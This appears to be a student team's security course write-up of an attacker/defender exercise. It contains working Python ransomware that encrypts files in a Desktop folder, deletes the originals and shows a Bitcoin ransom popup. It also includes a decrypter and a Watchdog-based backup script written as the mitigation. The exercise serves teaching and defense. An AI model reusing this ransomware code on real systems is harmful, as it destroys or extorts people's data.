💀👼In this team activity we are going to wear two hats.  The attacker will create proof of concept ransomware and the defender will seek to mitigate the threat.  This is the dichotomy of cyber security that we must deal with.

## Constraints
* Not a bash script or regurgitation of the commands shown in the video
* You could use Powershell, Python, C, C++, Go, ruby or any other compiled or interpreted languages.
* Do not use existing malware, you are authoring this code
* Target Windows or Linux (for those of you who want a stretch goal, you could make it work on linux and windows)
* You are welcome to use vcenter resources or your own. AWS is another option and I can provide access to an AWS sandbox for teams who are interested.


# Attacker
As the attacker, we wanted to create a basic Python script that will use an encryption key to encrypt an entire file directory. As we are using this on our own devices, we wanted to put some safeguards in place. These safeguards included:

* Targetting a SPECIFIC file directory on the Desktop, not the entire computer file directory.
* Allowing the encryption to target .txt, .pdf, .docx, etc.
* Blacklisting the encryption of .sys, .ini, .exe, etc. (The more important files you don't want encrypted in case the specific file directory doesn't work.)

We then wanted to make a "Decrypter" to decrypt the files we encrypted. This was simple to do as we reused the same key we used to encrypt the files in the first place.

## Example
For our example, we have our File Directory on the Desktop called "Encrypt Me." Inside, is a .txt file and a .pdf file. 

![image](https://github.com/MicahKezar/SEC-440/assets/71364527/5fa45d92-3e8e-4f08-a91f-23ac43353c79)

When we run our Encryption Script, we get hit with the following message:

![image](https://github.com/MicahKezar/SEC-440/assets/71364527/f2bf56e5-1007-48c1-aa72-a2e069eea9d3)

As you can see, the files are now .encrypted. And when we try to open them to see the contents...

![image](https://github.com/MicahKezar/SEC-440/assets/71364527/9de50c36-7d50-47bc-83ad-7c51b1bbfd0b)

The file is fully encrypted! 

When we run our decrypter, we get prompted with this nice little message:

![image](https://github.com/MicahKezar/SEC-440/assets/71364527/7607718f-374b-461a-8576-b2db46aa22ef)

And our files are back! We can even go into them and see the contents of them again!

![image](https://github.com/MicahKezar/SEC-440/assets/71364527/7ae39f34-d3d2-4652-9e20-b553a6e64bfd)


## Encryption Code
```
import os
from cryptography.fernet import Fernet
import tkinter as tk
from tkinter import messagebox
import sys
import time

# Generate Encryption Key
key = Fernet.generate_key()

# String Key in a file
with open ('filekey.key', 'wb') as filekey:
    filekey.write(key)

# Function to Encrypt Files
def encrypt_file(file_path, key):
    fernet = Fernet(key)
    with open(file_path, 'rb') as file:
        file_data = file.read()
        encrypted_data = fernet.encrypt(file_data)
    with open(file_path + '.encrypted', 'wb') as encrypted_file:
        encrypted_file.write(encrypted_data)

# Popup Message ("You got hit by ransomware!") or something
def show_popup(message):
    root = tk.Tk()
    root.withdraw()  # Hide the main window

    messagebox.showinfo("Important Message", message)

    root.mainloop()

# Directory to encrypt files from
directory_path = "C:\\Users\\micah\\Desktop\\EncryptMe"

# List of allowed file extensions to encrypt
allowed_extensions = ['.txt', '.pdf', '.docx', '.jpg', '.png', '.mp3', '.mp4']

# List of blacklisted system-related file extensions
blacklisted_extensions = ['.dll', '.exe', '.sys', '.ini']

for root, dirs, files in os.walk(directory_path):
    for file in files:
        file_path = os.path.join(root, file)
        file_extension = os.path.splitext(file_path)[1]

        if file_extension.lower() in allowed_extensions and file_extension.lower() not in blacklisted_extensions:
            encrypt_file(file_path, key)
            print(f"File '{file_path}' would be encrypted.")
            time.sleep(1)
            os.remove(file_path)
            print(f"Original file '{file_path}' has been deleted.")

# Ransomware Popup
message_text = "You just got hit by Ransomware! Pay $5 in Bitcoin to this Address (I need to buy Coffee): bc1qf0ynzyjsl3zs63jn7xr5hjrdkad9xpexyafxuj"
show_popup(message_text)

sys.exit()





# Useful Docs
# https://www.geeksforgeeks.org/encrypt-and-decrypt-files-using-python/
# https://stackoverflow.com/questions/73088119/how-would-i-encrypt-a-list-of-files-in-python-using-fernet
```

## Decryption Code

```
from cryptography.fernet import Fernet
import os
import tkinter as tk
from tkinter import messagebox
import sys

# Function to Decrypt Files
def decrypt_file(encrypted_file_path, key):
    fernet = Fernet(key)
    with open(encrypted_file_path, 'rb') as encrypted_file:
        encrypted_data = encrypted_file.read()
        decrypted_data = fernet.decrypt(encrypted_data)
    decrypted_file_path = encrypted_file_path[:-len('.encrypted')]
    with open(decrypted_file_path, 'wb') as decrypted_file:
        decrypted_file.write(decrypted_data)
    return decrypted_file_path  # Return the path of the decrypted file

def decrypt_files_in_folder(folder_path, key):
    for root, dirs, files in os.walk(folder_path):
        for file in files:
            if file.endswith('.encrypted'):
                encrypted_file_path = os.path.join(root, file)
                decrypted_file_path = decrypt_file(encrypted_file_path, key)

                # Remove the encrypted file after decryption
                os.remove(encrypted_file_path)
                print(f"Encrypted file '{encrypted_file_path}' has been decrypted and removed.")

# Popup Message ("You got hit by ransomware!") or something
def show_popup(message):
    root = tk.Tk()
    root.withdraw()  # Hide the main window

    messagebox.showinfo("Important Message", message)

    root.mainloop()

if __name__ == "__main__":
    key_file_path = 'filekey.key'
    with open(key_file_path, 'rb') as key_file:
        key = key_file.read()

    folder_to_decrypt = "C:\\Users\\micah\\Desktop\\EncryptMe"
    decrypt_files_in_folder(folder_to_decrypt, key)

# Ransomware Popup
message_text = "Your files are decrypted! Thanks for the coffee <3"
show_popup(message_text)

sys.exit()
```

# Mitigation: Watchdog 

[Link to watchdog download / documentation](https://pypi.org/project/watchdog/)

### Methodology

The methodology behind our mitigation was relatively simple. The idea was that because our ransomware would encrypt, create the new encrypted file, and **THEN** delete the original file; we could interrupt this process.

Our first step was to find a way of monitoring directory integrity, which came in the form of Watchdog (which we found on google very quickly). Now with a way of detecting file creation / editing events within our target directory, we were able to then take action automatically. We decided that creating a backup of the newly affected file would be the easiest way to maintain data integrity (as opposed to blocking the process); from here we decided to store the backup file in a desktop folder so that the file wasn't backed up to its initial folder (More on that later). After a couple test runs and general debugging, this proved an excellent solution to mitigating our ransomware.

### Debugging

* Initially, we tried to create the .backup file within the same directory. This however would cause the file to keep getting encrypted which would not be helpful.

* We also told the program to make backups of any files without the .encrypted tag, which would cause the program to continually duplicate backups. Which was especially funny when the ransomware would create an encrypted file before watchdog could react, which would then cause an infinite loop of duplicating fully encrypted backups (adding a .backup for each iteration)

### Code:

```
import os
import time
import shutil
from watchdog.observers import Observer
from watchdog.events import FileSystemEventHandler

# Event handler for file system events
class MyHandler(FileSystemEventHandler):
    def on_created(self, event):
        if event.is_directory:
            return

        file_path = event.src_path
        print(f"File '{file_path}' has been created.")

        # Check if the file already has a .backup extension
        if not file_path.lower().endswith('.backup'):
            # Create a backup folder on the desktop if it doesn't exist
            desktop_path = os.path.join(os.path.expanduser("~"), "Desktop")
            backups_folder = os.path.join(desktop_path, "Backups")
            os.makedirs(backups_folder, exist_ok=True)

            # Create a backup of the original file in the Backups folder
            backup_file_name = os.path.splitext(os.path.basename(file_path))[0]
            backup_path = os.path.join(backups_folder, backup_file_name + '.backup')
            original_file_path = file_path[:-len('.encrypted')]
            shutil.copy2(original_file_path, backup_path)
            print(f"Backup created: '{backup_path}'")

# Directory to monitor for changes
directory_path = "C:\\Users\\micah\\Desktop\\EncryptMe"

# Set up the watchdog observer and event handler
event_handler = MyHandler()
observer = Observer()
observer.schedule(event_handler, directory_path, recursive=True)

# Start the observer
observer.start()

try:
    while True:
        time.sleep(1)
except KeyboardInterrupt:
    observer.stop()

observer.join()

```